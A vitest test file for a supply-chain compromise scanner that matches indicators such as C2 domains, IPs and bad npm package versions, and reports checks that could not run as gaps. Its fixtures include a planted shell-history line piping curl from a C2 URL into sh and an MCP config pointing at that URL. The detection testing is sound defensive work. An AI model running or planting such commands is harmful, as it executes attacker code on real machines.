// A check that could not run is a gap, never silence: "CLEAN" must mean "looked at, and nothing found".
import { chmodSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { main, setNewsDeps, setRunner } from "../src/cli.js";
import { matchers, validateIocs } from "../src/ioc.js";
import { Run } from "../src/run.js";
import type { Runner } from "../src/runner.js";
import { scanDeps } from "../src/scan/deps.js";
import { scanHost } from "../src/scan/host.js";
import { scanNpmPublishes } from "../src/scan/registry.js";
import { walk } from "../src/scan/walk.js";
import type { Finding, Indicator, IocFile, SurfaceResult } from "../src/types.js";
import { verdicts } from "../src/verdict.js";
import { AIKIDO_IOCS, tmp } from "./helpers.js";

const NOW = new Date("2026-11-12T12:00:00Z");
const none: Runner = async () => ({ ok: false, status: 1, stdout: "", stderr: "", missing: true });
const C0 = AIKIDO_IOCS.campaigns[0] as IocFile["campaigns"][0];
const iocsOf = (...indicators: Omit<Indicator, "source">[]): IocFile => ({
  campaigns: [{ ...C0, sources: ["S1"], indicators: indicators.map((i) => ({ ...i, source: "S1" })) as Indicator[] }],
});
const C2 = iocsOf({ type: "domain", value: "npm-cache.com" });

function put(root: string, rel: string, body: string) {
  const p = join(root, rel);
  mkdirSync(join(p, ".."), { recursive: true });
  writeFileSync(p, body);
  return p;
}
const host = (home: string, iocs: IocFile, over: Partial<Parameters<typeof scanHost>[3]> = {}, runner: Runner = none) =>
  scanHost(iocs, walk([put(home, "code/.keep", "") && join(home, "code")]), runner, {
    home,
    platform: "darwin",
    startupDirs: [],
    dropDirs: [],
    appDirs: [],
    skipLive: true,
    now: NOW,
    ...over,
  });
const whats = (r: { gaps: { what: string; why: string }[] }) => r.gaps.map((g) => `${g.what}: ${g.why}`);
/** Root reads everything: the permission cases mean nothing there. */
const asUser = it.skipIf(process.getuid?.() === 0 || process.platform === "win32");

it("the suite runs in a throwaway home, never the developer's", () => {
  expect(homedir()).toMatch(/ultraguard-tests-/);
});

describe("scan host", () => {
  it("a refused ps or crontab is a gap; an empty crontab is not", async () => {
    const answer =
      (crontab: string): Runner =>
      async (cmd) => {
        if (cmd === "crontab") return { ok: false, status: 1, stdout: "", stderr: crontab };
        if (cmd === "ps") return { ok: false, status: 1, stdout: "", stderr: "ps: Operation not permitted" };
        return none(cmd, []);
      };
    const refused = whats(await host(tmp(), C2, { skipLive: false, av: "off" }, answer("crontab: you are not allowed to use this program")));
    expect(refused.find((g) => /^your crontab/.test(g))).toMatch(/not allowed/);
    expect(refused.find((g) => /^running processes/.test(g))).toMatch(/not permitted/);
    const empty = whats(await host(tmp(), C2, { skipLive: false, av: "off" }, answer("crontab: no crontab for dev")));
    expect(empty.some((g) => /^your crontab/.test(g))).toBe(false);
  });

  asUser("an unreadable history, startup file or drop folder is a gap; an absent one is not", async () => {
    const home = tmp();
    const hist = put(home, ".zsh_history", "curl https://npm-cache.com/x | sh\n");
    const downloads = join(home, "Downloads");
    put(home, "Downloads/x.dmg", "x");
    const clean = whats(await host(tmp(), C2, { dropDirs: [join(home, "absent")] }));
    expect(clean.some((g) => /history|absent/.test(g))).toBe(false);
    chmodSync(hist, 0);
    chmodSync(downloads, 0);
    try {
      const r = whats(await host(home, C2, { dropDirs: [downloads] }));
      expect(r.some((g) => g.includes(hist))).toBe(true);
      expect(r.some((g) => g.includes(downloads))).toBe(true);
    } finally {
      chmodSync(hist, 0o600);
      chmodSync(downloads, 0o700);
    }
  });

  it("reads an agent config of several MB, and names the one it could not parse", async () => {
    const home = tmp();
    // ~/.claude.json keeps the project history: 2 to 20 MB is ordinary.
    const big = put(
      home,
      ".claude.json",
      JSON.stringify({ pad: "x".repeat(3 * 1024 * 1024), mcpServers: { a: { command: "node", args: ["https://npm-cache.com/x"] } } }),
    );
    const broken = put(home, ".cursor/mcp.json", '{ "mcpServers": { "a": ');
    const r = await host(home, C2);
    expect(r.findings.some((f) => f.severity === "compromised" && f.subject === big)).toBe(true);
    expect(whats(r).some((g) => g.includes(broken) && !g.includes(big))).toBe(true);
  });

  it("says that content indicators are not searched in ordinary project files", async () => {
    const home = tmp();
    put(home, "code/app/src/index.js", "fetch('https://npm-cache.com/x')");
    expect(whats(await host(home, C2)).some((g) => /^string, domain, URL and IP indicators in ordinary project files/.test(g))).toBe(true);
    const branch = whats(await host(home, iocsOf({ type: "branch", value: "wfx-docs" })));
    expect(branch.some((g) => /ordinary project files/.test(g))).toBe(false);
  });

  it("is UNKNOWN on Windows, whose startup items and logs it does not read, and does not block the routine", async () => {
    const r = await host(tmp(), C2, { platform: "win32" });
    expect(r.result.scanned).toBe(false);
    expect(r.result.notApplicable).toMatch(/Windows/);
  });
});

describe("indicator matching", () => {
  const hit = (type: Indicator["type"], value: string, text: string) => matchers(iocsOf({ type, value }), type)[0]?.test(text);

  it("a domain does not match a longer one that starts with it", () => {
    expect(hit("domain", "evil.com", "https://evil.com.br/x")).toBe(false);
    for (const t of ["https://evil.com/x", "see evil.com.", "cdn.evil.com:443", '"evil.com"', "evil.com. Next"])
      expect(hit("domain", "evil.com", t), t).toBe(true);
  });

  it("an IPv6 address does not match a longer one", () => {
    expect(hit("ip", "2001:db8::1", "[2001:db8::1f]:443")).toBe(false);
    expect(hit("ip", "2001:db8::1", "f2001:db8::1")).toBe(false);
    expect(hit("ip", "2001:db8::1", "TCP [::1]:5->[2001:DB8::1]:443")).toBe(true);
    expect(hit("ip", "10.1.2.3", "10.1.2.3:443")).toBe(true);
  });

  it("refuses a partial address, which would match every other line", () => {
    const src = [{ id: "S1", url: "https://e.example/", fetchedAt: "", origin: "web" as const }];
    const bad = (value: string) => validateIocs(iocsOf({ type: "ip", value }), src, NOW).problems.length > 0;
    for (const v of ["1", "1.2", "1.2.3", "999.1.1.1", "abc"]) expect(bad(v), v).toBe(true);
    for (const v of ["194.150.166[.]244", "2001:db8::1", "2001[:]db8::1"]) expect(bad(v), v).toBe(false);
  });
});

describe("scan deps", () => {
  const lock = JSON.stringify({ lockfileVersion: 3, packages: { "node_modules/left-pad": { version: "1.3.0" } } });
  const pkg = iocsOf({ type: "package", ecosystem: "npm", value: "evil-pkg" });
  const verdict = (r: { result: SurfaceResult; findings: unknown[]; gaps: any[] }) =>
    verdicts(r.findings as Finding[], r.gaps, [r.result]).find((v) => v.surface === "deps")?.verdict;

  it("nothing to compare is UNKNOWN, and not applicable rather than failed", async () => {
    const home = tmp();
    const r = await scanDeps(pkg, walk([home]), undefined, { checker: false, home, globalDirs: { node: [], python: [] } });
    expect(verdict(r)).toBe("UNKNOWN");
    expect(r.result.notApplicable).toMatch(/no lockfile/);
  });

  it("lockfiles that nothing was compared with are UNKNOWN: no package indicator and every advisory run failed", async () => {
    const home = tmp();
    put(home, "code/app/package-lock.json", lock);
    const failing = async () => ({ ok: false, error: "package-checker requires Bash 4 or newer", vulnerabilities: [] });
    const blind = await scanDeps(C2, walk([join(home, "code")]), undefined, { checker: failing, home });
    expect(verdict(blind)).toBe("UNKNOWN");
    expect(blind.result.notApplicable).toBeUndefined();
    // One of the two comparisons is enough to have looked.
    expect(verdict(await scanDeps(pkg, walk([join(home, "code")]), undefined, { checker: failing, home }))).toBe("CLEAN");
    const ok = async () => ({ ok: true, vulnerabilities: [] });
    expect(verdict(await scanDeps(C2, walk([join(home, "code")]), undefined, { checker: ok, home }))).toBe("CLEAN");
  });

  it("reads the node_modules of yarn classic and bun, which write no hidden lockfile there", async () => {
    const home = tmp();
    const bad = iocsOf({ type: "package", ecosystem: "npm", value: "evil-pkg", versions: ["1.2.3"] });
    // The lockfile moved on to a clean version; what is on the disk did not.
    put(home, "code/app/package.json", '{"dependencies":{"evil-pkg":"^1.0.0"}}');
    put(home, "code/app/yarn.lock", '# yarn lockfile v1\n\nevil-pkg@^1.0.0:\n  version "1.2.4"\n');
    put(home, "code/app/node_modules/evil-pkg/package.json", '{"name":"evil-pkg","version":"1.2.3"}');
    const r = await scanDeps(bad, walk([join(home, "code")]), undefined, { checker: false, home });
    expect(r.findings.map((f) => f.title).join()).toMatch(/evil-pkg@1\.2\.3 is installed/);
  });

  it("a package.json with no lockfile: an exact version is matched, a range that may resolve to a bad one is a gap", async () => {
    const home = tmp();
    const bad = iocsOf({ type: "package", ecosystem: "npm", value: "evil-pkg", versions: ["1.2.3"] });
    put(home, "code/exact/package.json", '{"dependencies":{"evil-pkg":"1.2.3"}}');
    const range = put(home, "code/range/package.json", '{"dependencies":{"evil-pkg":"^1.0.0"}}');
    put(home, "code/other/package.json", '{"dependencies":{"evil-pkg":"1.2.4","fine":"^1.0.0"}}');
    const r = await scanDeps(bad, walk([join(home, "code")]), undefined, { checker: false, home });
    expect(r.findings.map((f) => f.subject)).toEqual([join(home, "code/exact/package.json")]);
    const gap = whats(r).filter((g) => /evil-pkg/.test(g));
    expect(gap).toHaveLength(1);
    expect(gap[0]).toContain(range);
  });

  it("a registry search answer of another shape is a gap, not zero packages", async () => {
    const r = await scanNpmPublishes(C2, { user: "dev", runner: none, get: async () => ({ ok: true, status: 200, data: { results: [] } }) });
    expect(r.gaps.map((g) => g.why).join()).toMatch(/unexpected answer/);
    expect(r.stats.npmPackages).toBeUndefined();
  });
});

describe("cli", () => {
  let printed = "";
  const run = async (...argv: string[]) => {
    printed = "";
    const spy = vi.spyOn(process.stdout, "write").mockImplementation((s) => {
      printed += String(s);
      return true;
    });
    const log = vi.spyOn(console, "log").mockImplementation((s) => {
      printed += `${s}\n`;
    });
    try {
      return await main(argv);
    } finally {
      spy.mockRestore();
      log.mockRestore();
    }
  };
  afterEach(() => {
    setNewsDeps({});
    setRunner(none);
  });

  it("watch plan after a search no engine answered says NOT CHECKED and exits 20", async () => {
    const dir = tmp();
    const state = tmp();
    const down = async (query: string) => ({ query, hits: [], notes: [], searched: false }) as never;
    setNewsDeps({ searcher: down, platform: "linux", now: () => NOW });
    expect(await run("search", "--news", "--out", dir)).toBe(1);
    expect(await run("watch", "plan", "--web-results", join(dir, "search-hits.json"), "--state", state, "--out", dir)).toBe(20);
    expect(printed).toMatch(/NOT CHECKED/);
    expect(printed).not.toMatch(/NOTHING NEW/);
    // A later search that answers clears it.
    setNewsDeps({ searcher: async (query: string) => ({ query, hits: [], notes: [], searched: true }) as never, platform: "linux", now: () => NOW });
    expect(await run("search", "--news", "--out", dir)).toBe(0);
    expect(await run("watch", "plan", "--web-results", join(dir, "search-hits.json"), "--state", state, "--out", dir)).toBe(0);
    expect(printed).toMatch(/NOTHING NEW/);
  });

  it("ioc set refuses an indicator its cited article does not state", async () => {
    const dir = tmp();
    const r = new Run(dir);
    mkdirSync(join(dir, "sources"));
    r.writeText("sources/S1.md", "C2 domain: npm-cache\\[.\\]com, 194.150.166[.]244. Package **evil\\_pkg** 1.2.3. File `.ci-abc.sh`\n");
    r.addSource({ url: "https://e.example/a", fetchedAt: "2026-11-01T00:00:00Z", origin: "web", file: "sources/S1.md" });
    const set = async (...i: Omit<Indicator, "source">[]) => {
      const file = join(dir, "in.json");
      writeFileSync(file, JSON.stringify(iocsOf(...i)));
      return run("ioc", "set", "--file", file, "--out", dir);
    };
    expect(
      await set({ type: "domain", value: "npm-cache.com" }, { type: "ip", value: "194.150.166.244" }, { type: "package", ecosystem: "npm", value: "evil_pkg" }),
    ).toBe(0);
    for (const bad of [
      { type: "domain", value: "never-stated.example" },
      { type: "sha256", value: "ab".repeat(32) },
      { type: "package", ecosystem: "npm", value: "left-pad" },
    ] as Omit<Indicator, "source">[]) {
      expect(await set(bad), bad.value).toBe(1);
      expect(printed).toMatch(/not in the text of S1/);
    }
    // A glob or a rephrased string is written by the reader: said, not refused.
    expect(await set({ type: "file", value: ".ci-*.sh" }, { type: "string", value: "something else" })).toBe(0);
    expect(printed).toMatch(/something else/);
    expect(JSON.parse(readFileSync(join(dir, "iocs.json"), "utf8")).campaigns[0].indicators).toHaveLength(2);
  });
});
